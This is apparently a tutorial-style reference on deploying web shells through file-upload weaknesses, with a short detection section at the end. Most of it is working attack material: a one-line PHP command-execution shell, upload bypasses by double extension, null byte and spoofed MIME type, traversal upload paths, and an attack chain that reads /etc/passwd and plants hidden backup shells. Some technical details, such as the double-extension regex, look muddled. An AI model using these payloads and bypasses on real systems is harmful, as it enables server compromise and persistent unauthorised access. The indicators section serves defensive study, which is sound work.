# Web Shell Deployment Methods

## Vulnerability Categories

### 1. File Upload Vulnerabilities

**No Validation:**
```html
<form method="POST" enctype="multipart/form-data">
    <input type="file" name="file">
    <input type="submit">
</form>
```
No checks → Direct shell upload possible

**Weak Extension Checking:**
```php
if (strpos($_FILES['file']['name'], '.php') === false) {
    move_uploaded_file(...);
}
```
Problem: `shell.php.jpg` bypasses check

**Type Verification Issues:**
```php
if ($_FILES['file']['type'] == 'image/jpeg') {
    move_uploaded_file(...);
}
```
Problem: Client sends MIME type (easily spoofed)

### 2. Directory Traversal

**Upload to arbitrary location:**
```
POST /upload.php?dir=../../
POST /admin/upload.php?path=../../../var/www/html
```

### 3. Server Misconfiguration

**Executable upload directories:**
```
/uploads/         (Should be non-executable)
/images/          (Misconfigured)
/tmp/             (World-writable)
```

### 4. Existing File Modification

**Template injection:**
```
Access: wp-content/themes/active/
Modify: functions.php (add malicious code)
Result: Shell persists in legitimate file
```

**Database-backed content:**
```
WordPress: posts, pages stored in database
Modify post content: Include web shell code
Result: Shell executed when post viewed
```

## Deployment Scenarios

### Scenario 1: Simple POST Upload

```
Attacker sends:
POST /upload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=----

------
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: application/x-php

<?php system($_GET['cmd']); ?>
------

Server Response:
HTTP/1.1 200 OK
File uploaded successfully

Attacker accesses:
GET /uploads/shell.php?cmd=whoami
```

### Scenario 2: Double Extension Bypass

```
Submit: shell.php.jpg
Server check:
  - Extension = .jpg ✓ Passes
  - Moves to: /uploads/shell.php.jpg

Apache configured to execute .php:
  - Sees: shell.php.jpg
  - Matches: ^.+\.php with .jpg.php
  - Executes as: PHP

Result: Shell executes despite .jpg extension
```

### Scenario 3: Null Byte Injection

```
Submit: shell.php%00.jpg
Server check:
  - Extension = .jpg ✓ Passes
  - Filename: shell.php%00.jpg

Server saves:
  - Interprets null byte
  - Saves as: shell.php (null byte truncates)
  - Executes as: PHP

(Patched in modern PHP but historical exploit)
```

## Attack Chain Example

```
1. Reconnaissance
   └─ Find upload form at /profile/avatar.php

2. Test Validation
   POST /upload.php?file=test.php
   Response: Invalid file type

3. Bypass Attempt
   POST /upload.php?file=shell.php.jpg
   Response: File uploaded to /uploads/shell.php.jpg

4. Web Server Config Check
   .php files executable in /uploads ✓

5. Shell Execution
   GET /uploads/shell.php.jpg?cmd=whoami
   Response: root (shell executes!)

6. Persistence
   Attacker uploads backup shells:
   └─ /admin/cache.php
   └─ /temp/session.php
   └─ /.hidden/test.php

7. Further Exploitation
   GET /uploads/shell.php.jpg?cmd=id
   GET /uploads/shell.php.jpg?cmd=cat%20/etc/passwd
   GET /uploads/shell.php.jpg?cmd=ps%20aux
```

## Detection During Deployment

### Log Indicators

```
POST /upload.php HTTP/1.1        ← Upload request
200 OK                           ← Success

GET /uploads/shell.php HTTP/1.1  ← Shell access
?cmd=whoami                      ← Command execution
200 OK                           ← Success
```

### File System Indicators

```
New file: shell.php
- Owner: www-data
- Modified: 2025-07-23 14:32:10
- Size: 45 bytes
- Permissions: -rw-r--r--
- Content: <?php system($_GET['cmd']); ?>
```

### Network Traffic Indicators

```
POST /upload.php
Content-Type: multipart/form-data
boundary=----WebKitFormBoundary

[Binary data]
<?php system($_GET['cmd']); ?>
[Binary data]
```

